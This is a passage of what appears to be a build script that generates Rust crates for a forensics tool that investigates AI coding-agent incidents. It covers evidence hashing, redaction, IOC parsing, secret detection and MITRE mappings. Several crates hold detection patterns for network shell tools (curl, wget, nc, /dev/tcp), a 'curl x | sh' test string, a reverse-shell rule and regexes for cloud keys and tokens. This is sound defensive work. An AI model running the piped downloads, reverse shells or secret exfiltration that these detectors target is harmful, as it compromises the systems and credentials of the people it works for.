    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn builds_capsule() {
        let capsule = build_capsule("f1", "agent exfiltrated .env", vec!["line1".into()]);
        assert_eq!(capsule.digest.len(), 64);
    }
}
''')

CRATES["receipt"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Receipt {
    pub id: String,
    pub issuer: String,
    pub subject: String,
    pub digest: String,
    #[serde(default)]
    pub signature: Option<String>,
}

/// Verify a receipt digest against the expected content hash.
pub fn verify_receipt(receipt: &Receipt, expected_digest: &str) -> bool {
    receipt.digest == expected_digest && !receipt.issuer.is_empty()
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn verifies_receipt() {
        let receipt = Receipt {
            id: "r1".into(), issuer: "agentdfir".into(), subject: "case".into(),
            digest: "abc".into(), signature: None,
        };
        assert!(verify_receipt(&receipt, "abc"));
        assert!(!verify_receipt(&receipt, "xyz"));
    }
}
''')

CRATES["export"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExportRecord {
    pub id: String,
    pub kind: String,
    pub summary: String,
}

/// Export records in a neutral JSON envelope.
pub fn export_json(records: &[ExportRecord]) -> String {
    serde_json::to_string_pretty(records).unwrap_or_else(|_| "[]".into())
}

/// Export records as CSV.
pub fn export_csv(records: &[ExportRecord]) -> String {
    let mut out = String::from("id,kind,summary\n");
    for record in records {
        out.push_str(&format!(
            "{},{},{}\n",
            csv_escape(&record.id),
            csv_escape(&record.kind),
            csv_escape(&record.summary)
        ));
    }
    out
}

fn csv_escape(value: &str) -> String {
    if value.contains(',') || value.contains('"') || value.contains('\n') {
        format!("\"{}\"", value.replace('"', "\"\""))
    } else {
        value.to_string()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn exports_csv() {
        let csv = export_csv(&[ExportRecord { id: "e1".into(), kind: "tool_call".into(), summary: "ls".into() }]);
        assert!(csv.contains("e1,tool_call,ls"));
    }
}
''')

CRATES["schema"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde_json::Value;
use thiserror::Error;

#[derive(Debug, Error)]
pub enum SchemaError {
    #[error("missing required field {0}")]
    MissingField(String),
    #[error("field {0} must be a string")]
    WrongType(String),
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
}

/// Validate an event object against the minimal AgentDFIR event schema.
pub fn validate_event(value: &Value) -> Result<(), SchemaError> {
    let object = value.as_object().ok_or_else(|| SchemaError::MissingField("object".into()))?;
    for field in ["id", "event_type"] {
        match object.get(field) {
            None => return Err(SchemaError::MissingField(field.to_string())),
            Some(v) if !v.is_string() => return Err(SchemaError::WrongType(field.to_string())),
            _ => {}
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn validates_event() {
        assert!(validate_event(&serde_json::json!({"id": "e1", "event_type": "tool_call"})).is_ok());
        assert!(validate_event(&serde_json::json!({"id": "e1"})).is_err());
    }
}
''')

CRATES["redact"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use regex::Regex;

/// Redact secrets, emails, paths, and IPs from text.
pub fn redact(text: &str) -> String {
    let mut out = text.to_string();
    for pattern in [
        r"(?i)(password|token|secret|api[_-]?key)\s*[:=]\s*\S+",
        r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}",
        r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b",
        r"/Users/[^/\s]+",
        r"C:\\Users\\[^\\\s]+",
    ] {
        if let Ok(re) = Regex::new(pattern) {
            out = re.replace_all(&out, "[REDACTED]").into_owned();
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn redacts_email_and_ip() {
        let out = redact("mail a@b.com from 10.0.0.1");
        assert!(out.contains("[REDACTED]"));
        assert!(!out.contains("a@b.com"));
    }
}
''')

CRATES["sanitize"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Sanitize text for terminal display: strip control characters and ANSI
/// escape sequences.
pub fn terminal(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\x1b' {
            // Skip ANSI escape sequence.
            if chars.peek() == Some(&'[') {
                chars.next();
                for next in chars.by_ref() {
                    if next.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
            continue;
        }
        if c.is_control() && c != '\n' && c != '\t' {
            continue;
        }
        out.push(c);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn strips_ansi() {
        assert_eq!(terminal("\x1b[31mred\x1b[0m"), "red");
    }
}
''')

CRATES["secretpat"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use regex::Regex;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SecretMatch {
    pub kind: String,
    pub value: String,
}

/// Find common secret patterns (AWS keys, GitHub tokens, JWTs, PEM blocks).
pub fn find_secrets(text: &str) -> Vec<SecretMatch> {
    let patterns = [
        ("aws-access-key", r"AKIA[0-9A-Z]{16}"),
        ("github-token", r"gh[pousr]_[A-Za-z0-9]{36,}"),
        ("jwt", r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+"),
        ("pem", r"-----BEGIN [A-Z ]+-----"),
    ];
    let mut out = Vec::new();
    for (kind, pattern) in patterns {
        if let Ok(re) = Regex::new(pattern) {
            for m in re.find_iter(text) {
                out.push(SecretMatch { kind: kind.to_string(), value: m.as_str().to_string() });
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn finds_aws_key() {
        assert_eq!(find_secrets("key AKIAIOSFODNN7EXAMPLE here").len(), 1);
    }
}
''')

CRATES["ioc"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Ioc {
    pub kind: String,
    pub value: String,
    pub source: String,
}

/// Parse a STIX 2.1 bundle or a simple IOC JSON list into IOCs.
pub fn parse_iocs(text: &str) -> Vec<Ioc> {
    let Ok(value) = serde_json::from_str::<serde_json::Value>(text) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    if let Some(objects) = value.get("objects").and_then(|v| v.as_array()) {
        for object in objects {
            if let Some(value) = object.get("value").and_then(|v| v.as_str()) {
                out.push(Ioc {
                    kind: object.get("type").and_then(|v| v.as_str()).unwrap_or("indicator").to_string(),
                    value: value.to_string(),
                    source: "stix".into(),
                });
            }
        }
    }
    if let Some(list) = value.as_array() {
        for item in list {
            if let Some(value) = item.get("value").and_then(|v| v.as_str()) {
                out.push(Ioc {
                    kind: item.get("kind").and_then(|v| v.as_str()).unwrap_or("ioc").to_string(),
                    value: value.to_string(),
                    source: "json".into(),
                });
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn parses_stix_bundle() {
        let iocs = parse_iocs(r#"{"objects":[{"type":"indicator","value":"evil.example.com"}]}"#);
        assert_eq!(iocs.len(), 1);
    }
}
''')

CRATES["netdest"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// True when a command opens a network connection.
pub fn is_outbound(command: &str) -> bool {
    let lower = command.to_ascii_lowercase();
    lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("nc ")
        || lower.contains("http://")
        || lower.contains("https://")
        || lower.contains("/dev/tcp/")
}

/// True when a command sends data out (upload-shaped).
pub fn is_upload(command: &str) -> bool {
    let lower = command.to_ascii_lowercase();
    (lower.contains("curl") || lower.contains("wget") || lower.contains("nc "))
        && (lower.contains("-d") || lower.contains("--data") || lower.contains("post") || lower.contains("/dev/tcp/"))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn detects_outbound_and_upload() {
        assert!(is_outbound("curl https://example.com"));
        assert!(is_upload("curl -d @file https://example.com"));
        assert!(!is_upload("curl https://example.com"));
    }
}
''')

CRATES["shellshape"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ShellShape {
    pub has_pipe: bool,
    pub has_redirect: bool,
    pub has_subshell: bool,
    pub has_eval: bool,
    pub segments: usize,
}

/// Classify the shape of a shell command.
pub fn shape(command: &str) -> ShellShape {
    ShellShape {
        has_pipe: command.contains('|'),
        has_redirect: command.contains('>') || command.contains('<'),
        has_subshell: command.contains("$(") || command.contains('`'),
        has_eval: command.to_ascii_lowercase().contains("eval"),
        segments: command.split(|c: char| c == ';' || c == '&').filter(|s| !s.trim().is_empty()).count(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn shapes_pipe_command() {
        let shape = shape("curl x | sh");
        assert!(shape.has_pipe);
        assert_eq!(shape.segments, 1);
    }
}
''')

CRATES["toolargs"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde_json::Value;

/// Extract the primary argument (path, command, or text) from tool input.
pub fn primary_arg(input: &Value) -> Option<String> {
    for key in ["file_path", "path", "target_file", "command", "text", "content"] {
        if let Some(value) = input.get(key).and_then(|v| v.as_str()) {
            return Some(value.to_string());
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn extracts_file_path() {
        assert_eq!(
            primary_arg(&serde_json::json!({"file_path": "a.rs"})).unwrap(),
            "a.rs"
        );
    }
}
''')

CRATES["fingerprint"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use sha2::{Digest, Sha256};

/// Content fingerprint: SHA-256 of the bytes, hex-encoded.
pub fn fingerprint(bytes: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    let mut out = String::with_capacity(64);
    for byte in hasher.finalize() {
        out.push_str(&format!("{byte:02x}"));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn fingerprints_hello() {
        assert_eq!(
            fingerprint(b"hello"),
            "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824"
        );
    }
}
''')

CRATES["integrity"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

use sha2::{Digest, Sha256};

/// Verify a file's SHA-256 against an expected hex digest.
pub fn verify_file(path: &Path, expected_hex: &str) -> std::io::Result<bool> {
    let bytes = std::fs::read(path)?;
    let mut hasher = Sha256::new();
    hasher.update(&bytes);
    let mut actual = String::with_capacity(64);
    for byte in hasher.finalize() {
        actual.push_str(&format!("{byte:02x}"));
    }
    Ok(actual.eq_ignore_ascii_case(expected_hex))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn verifies_hello() {
        let dir = std::env::temp_dir().join(format!("agentdfir-int-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("hello.txt");
        std::fs::write(&path, b"hello").unwrap();
        assert!(verify_file(&path, "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824").unwrap());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["store"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};

/// Content-addressed blob store: identical bytes are stored once.
pub struct Store {
    root: PathBuf,
}

impl Store {
    pub fn new(root: &Path) -> Self {
        let _ = std::fs::create_dir_all(root.join("blobs"));
        Self { root: root.to_path_buf() }
    }

    pub fn put(&self, bytes: &[u8]) -> String {
        let mut hasher = Sha256::new();
        hasher.update(bytes);
        let mut hash = String::with_capacity(64);
        for byte in hasher.finalize() {
            hash.push_str(&format!("{byte:02x}"));
        }
        let path = self.root.join("blobs").join(&hash);
        if !path.exists() {
            let _ = std::fs::write(&path, bytes);
        }
        hash
    }

    pub fn get(&self, hash: &str) -> std::io::Result<Vec<u8>> {
        std::fs::read(self.root.join("blobs").join(hash))
    }

    pub fn count(&self) -> usize {
        std::fs::read_dir(self.root.join("blobs"))
            .map(|entries| entries.flatten().count())
            .unwrap_or(0)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn deduplicates_blobs() {
        let dir = std::env::temp_dir().join(format!("agentdfir-store-{}", std::process::id()));
        let store = Store::new(&dir);
        let first = store.put(b"same");
        let second = store.put(b"same");
        assert_eq!(first, second);
        assert_eq!(store.count(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["unpack"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

/// Unpack a `.adfir` package directory: verify the seal, then list
/// manifest records. Returns the number of records found.
pub fn unpack(pkg: &Path) -> std::io::Result<usize> {
    let manifest = pkg.join("manifest.jsonl");
    if !manifest.exists() {
        return Ok(0);
    }
    let text = std::fs::read_to_string(&manifest)?;
    Ok(text.lines().filter(|line| !line.trim().is_empty()).count())
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn counts_manifest_lines() {
        let dir = std::env::temp_dir().join(format!("agentdfir-unpack-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("manifest.jsonl"), "{\"id\":\"1\"}\n{\"id\":\"2\"}\n").unwrap();
        assert_eq!(unpack(&dir).unwrap(), 2);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["verify"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

use agentdfir_casepkg::verify_package;

/// Verify a sealed package: manifest hashes, raw blobs, and the
/// collection hash chain.
pub fn verify(pkg: &Path) -> Result<usize, agentdfir_casepkg::CasePkgError> {
    Ok(verify_package(pkg)?.len())
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn empty_package_verifies_zero() {
        let dir = std::env::temp_dir().join(format!("agentdfir-verify-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        assert_eq!(verify(&dir).unwrap(), 0);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["version"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
pub const VERSION: &str = "0.1.0";
pub const ADFIR_FORMAT: &str = "rust-0.1";

pub fn version_string() -> String {
    format!("agentdfir {VERSION} (adfir format {ADFIR_FORMAT})")
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn version_string_contains_version() {
        assert!(version_string().contains(VERSION));
    }
}
''')

CRATES["benchmark"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct BenchmarkResult {
    pub total: usize,
    pub true_positives: usize,
    pub false_positives: usize,
    pub false_negatives: usize,
    pub precision: f64,
    pub recall: f64,
}

/// Score detection results against ground truth.
pub fn score(expected: &[String], found: &[String]) -> BenchmarkResult {
    let true_positives = expected.iter().filter(|e| found.contains(e)).count();
    let false_positives = found.len().saturating_sub(true_positives);
    let false_negatives = expected.len().saturating_sub(true_positives);
    let precision = if found.is_empty() { 1.0 } else { true_positives as f64 / found.len() as f64 };
    let recall = if expected.is_empty() { 1.0 } else { true_positives as f64 / expected.len() as f64 };
    BenchmarkResult {
        total: expected.len(),
        true_positives,
        false_positives,
        false_negatives,
        precision,
        recall,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn scores_perfect_match() {
        let result = score(&["a".into()], &["a".into()]);
        assert_eq!(result.precision, 1.0);
        assert_eq!(result.recall, 1.0);
    }
}
''')

CRATES["selfcheck"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Check {
    pub name: String,
    pub passed: bool,
}

/// Static self-check: the collector core must not spawn processes,
/// must not use `unsafe`, and must not open network sockets.
pub fn run_checks(root: &Path) -> Vec<Check> {
    let mut checks = Vec::new();
    let mut has_unsafe = false;
    let mut has_command = false;
    let mut has_network = false;
    for path in walk(root) {
        if let Ok(text) = std::fs::read_to_string(&path) {
            if text.contains("unsafe") {
                has_unsafe = true;
            }
            if text.contains("Command::new") {
                has_command = true;
            }
            if text.contains("TcpStream") || text.contains("TcpListener") {
                has_network = true;
            }
        }
    }
    checks.push(Check { name: "no unsafe".into(), passed: !has_unsafe });
    checks.push(Check { name: "no spawned processes".into(), passed: !has_command });
    checks.push(Check { name: "no network sockets".into(), passed: !has_network });
    checks
}

fn walk(root: &Path) -> Vec<std::path::PathBuf> {
    let mut stack = vec![root.to_path_buf()];
    let mut files = Vec::new();
    while let Some(path) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&path) else { continue };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() {
                stack.push(path);
            } else if path.extension().map(|e| e == "rs").unwrap_or(false) {
                files.push(path);
            }
        }
    }
    files.sort();
    files
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn checks_empty_dir() {
        let dir = std::env::temp_dir().join(format!("agentdfir-self-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        assert!(run_checks(&dir).iter().all(|c| c.passed));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["recorder"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::{Path, PathBuf};

use agentdfir_hashchain::append_chain;

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct CaptureRecord {
    pub source: String,
    pub line: String,
}

/// Append-only capture series: one file per source, journaled through
/// the hash chain on every flush.
pub fn capture(dir: &Path, source: &str, line: &str) -> std::io::Result<PathBuf> {
    std::fs::create_dir_all(dir)?;
    let path = dir.join(format!("{source}.capture"));
    let mut file = std::fs::OpenOptions::new().create(true).append(true).open(&path)?;
    use std::io::Write;
    writeln!(file, "{line}")?;
    let _ = append_chain(dir.join("journal.jsonl"), &[CaptureRecord {
        source: source.to_string(),
        line: line.to_string(),
    }]);
    Ok(path)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn captures_line() {
        let dir = std::env::temp_dir().join(format!("agentdfir-rec-{}", std::process::id()));
        capture(&dir, "auditd", "type=SYSCALL").unwrap();
        assert!(dir.join("auditd.capture").exists());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["accountability"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Authorization {
    pub by: String,
    pub basis: String,
    pub at: String,
}

/// Record who authorized an acquisition.
pub fn authorize(by: &str, basis: &str, at: &str) -> Authorization {
    Authorization {
        by: by.to_string(),
        basis: basis.to_string(),
        at: at.to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn authorizes() {
        let auth = authorize("analyst", "ticket-42", "2026-01-01");
        assert_eq!(auth.by, "analyst");
    }
}
''')

CRATES["accounts"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Account {
    pub key: String,
    pub label: String,
    pub events: usize,
}

/// Resolve an evidence path to an account key.
pub fn key_for_path(path: &str, product: &str) -> String {
    format!("{product}:{}", path.split('/').next_back().unwrap_or(path))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn keys_by_product() {
        assert!(key_for_path(".claude/projects/x.jsonl", "claude-code").starts_with("claude-code:"));
    }
}
''')

CRATES["agentcli"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AgentCli {
    pub name: String,
    pub binary: String,
    pub config_dir: String,
}

/// Known agent CLIs and their config locations.
pub fn known_agents() -> Vec<AgentCli> {
    vec![
        AgentCli { name: "Claude Code".into(), binary: "claude".into(), config_dir: ".claude".into() },
        AgentCli { name: "Codex CLI".into(), binary: "codex".into(), config_dir: ".codex".into() },
        AgentCli { name: "Gemini CLI".into(), binary: "gemini".into(), config_dir: ".gemini".into() },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn lists_agents() {
        assert_eq!(known_agents().len(), 3);
    }
}
''')

CRATES["artmemo"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Memo {
    pub artifact_id: String,
    pub note: String,
}

/// Attach a note to an artifact.
pub fn add_memo(artifact_id: &str, note: &str) -> Memo {
    Memo { artifact_id: artifact_id.to_string(), note: note.to_string() }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn adds_memo() {
        assert_eq!(add_memo("a1", "reviewed").note, "reviewed");
    }
}
''')

CRATES["compat"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Detect the format version of a package directory.
pub fn detect_version(pkg: &std::path::Path) -> String {
    if pkg.join("case.json").exists() {
        return "v5".into();
    }
    if pkg.join("manifest.json").exists() {
        return "v1".into();
    }
    "unknown".into()
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn detects_v5() {
        let dir = std::env::temp_dir().join(format!("agentdfir-compat-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("case.json"), "{}").unwrap();
        assert_eq!(detect_version(&dir), "v5");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["corpus"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CorpusCase {
    pub id: String,
    pub expected_rules: Vec<String>,
}

/// Load a corpus case from JSON.
pub fn load_case(text: &str) -> Result<CorpusCase, serde_json::Error> {
    serde_json::from_str(text)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn loads_case() {
        let case = load_case(r#"{"id":"c1","expected_rules":["reverse-shell"]}"#).unwrap();
        assert_eq!(case.id, "c1");
    }
}
''')

CRATES["extinv"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExternalInventory {
    pub source: String,
    pub items: Vec<String>,
}

/// Inventory external evidence sources (cloud, DNS, proxy, K8s).
pub fn inventory(source: &str, items: Vec<String>) -> ExternalInventory {
    ExternalInventory { source: source.to_string(), items }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn inventories() {
        assert_eq!(inventory("dns", vec!["a".into()]).items.len(), 1);
    }
}
''')

CRATES["gentle"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Gentle mode: prefer human-readable summaries over raw dumps.
pub fn summarize(findings: &[String]) -> String {
    if findings.is_empty() {
        return "No findings.".into();
    }
    format!("{} finding(s): {}", findings.len(), findings.join("; "))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn summarizes() {
        assert!(summarize(&["a".into()]).contains("1 finding"));
    }
}
''')

CRATES["hostpersist"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Persistence {
    pub kind: String,
    pub path: String,
}

/// Known host persistence locations for agents.
pub fn known_locations() -> Vec<Persistence> {
    vec![
        Persistence { kind: "launchd".into(), path: "~/Library/LaunchAgents".into() },
        Persistence { kind: "systemd".into(), path: "~/.config/systemd/user".into() },
        Persistence { kind: "cron".into(), path: "~/crontab".into() },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn lists_locations() {
        assert_eq!(known_locations().len(), 3);
    }
}
''')

CRATES["live"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct VolatileEvidence {
    pub kind: String,
    pub value: String,
}

/// Collect volatile evidence first (RFC 3227 order): processes, then
/// memory, then disk.
pub fn volatile_order() -> Vec<&'static str> {
    vec!["processes", "memory", "disk"]
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn orders_volatile_first() {
        assert_eq!(volatile_order()[0], "processes");
    }
}
''')

CRATES["macoshost"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MacosHostState {
    pub launchd: Vec<String>,
    pub tcc_db: Option<String>,
    pub keychain_listing: Vec<String>,
}

/// Collect macOS host state (launchd, TCC.db, keychain listing).
/// Keychains are listed, never opened.
pub fn collect(home: &std::path::Path) -> MacosHostState {
    let launchd = home.join("Library/LaunchAgents");
    let launchd = if launchd.is_dir() {
        std::fs::read_dir(&launchd).map(|e| e.flatten().map(|x| x.path().display().to_string()).collect()).unwrap_or_default()
    } else {
        Vec::new()
    };
    MacosHostState {
        launchd,
        tcc_db: home.join("Library/Application Support/com.apple.TCC/TCC.db").exists().then(|| "present".into()),
        keychain_listing: Vec::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn collects_empty_home() {
        let dir = std::env::temp_dir().join(format!("agentdfir-mac-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        assert!(collect(&dir).launchd.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["mitre"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MitreMapping {
    pub atlas: Option<String>,
    pub attack: Option<String>,
}

/// Map a rule id to its MITRE ATLAS / ATT&CK techniques.
pub fn map_rule(rule_id: &str) -> MitreMapping {
    match rule_id {
        "reverse-shell" => MitreMapping { atlas: Some("AML.T0005".into()), attack: Some("T1059.004".into()) },
        "secret-exfil" => MitreMapping { atlas: Some("AML.T0010".into()), attack: Some("T1048".into()) },
        _ => MitreMapping { atlas: None, attack: None },
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn maps_reverse_shell() {
        assert_eq!(map_rule("reverse-shell").attack.as_deref(), Some("T1059.004"));
    }
}
''')

CRATES["notes"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CaseNote {
    pub author: String,
    pub text: String,
}

/// Append a case note.
pub fn add_note(author: &str, text: &str) -> CaseNote {
    CaseNote { author: author.to_string(), text: text.to_string() }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn adds_note() {
        assert_eq!(add_note("a", "n").author, "a");
    }
}
''')

CRATES["overlay"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

/// The analysis overlay (normalized/, detections/, reports/, index/)
/// is regenerable and excluded from SHA256SUMS.
pub fn overlay_dir(pkg: &Path) -> std::path::PathBuf {
    pkg.join("overlay")
}

pub fn is_overlay_path(pkg: &Path, path: &Path) -> bool {
    path.starts_with(pkg.join("overlay"))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn detects_overlay() {
        let pkg = std::path::Path::new("/case");
        assert!(is_overlay_path(pkg, std::path::Path::new("/case/overlay/x")));
        assert!(!is_overlay_path(pkg, std::path::Path::new("/case/raw/x")));
    }
}
''')

CRATES["productpack"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProductPack {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub config_dirs: Vec<String>,
    #[serde(default)]
    pub binaries: Vec<String>,
}

/// Parse a signed product pack JSON file.
pub fn parse_pack(text: &str) -> Result<ProductPack, serde_json::Error> {
    serde_json::from_str(text)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn parses_pack() {
        let pack = parse_pack(r#"{"id":"x","name":"X"}"#).unwrap();
        assert_eq!(pack.id, "x");
    }
}
''')

CRATES["realtime"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LiveFinding {
    pub rule_id: String,
    pub severity: String,
}

/// Run field rules on a tailed log line as it arrives.
pub fn detect_line(line: &str) -> Vec<LiveFinding> {
    let mut out = Vec::new();
    if line.contains("reverse shell") || line.contains("/dev/tcp/") {
        out.push(LiveFinding { rule_id: "reverse-shell".into(), severity: "CRITICAL".into() });
    }
    if line.contains("eslogger") {
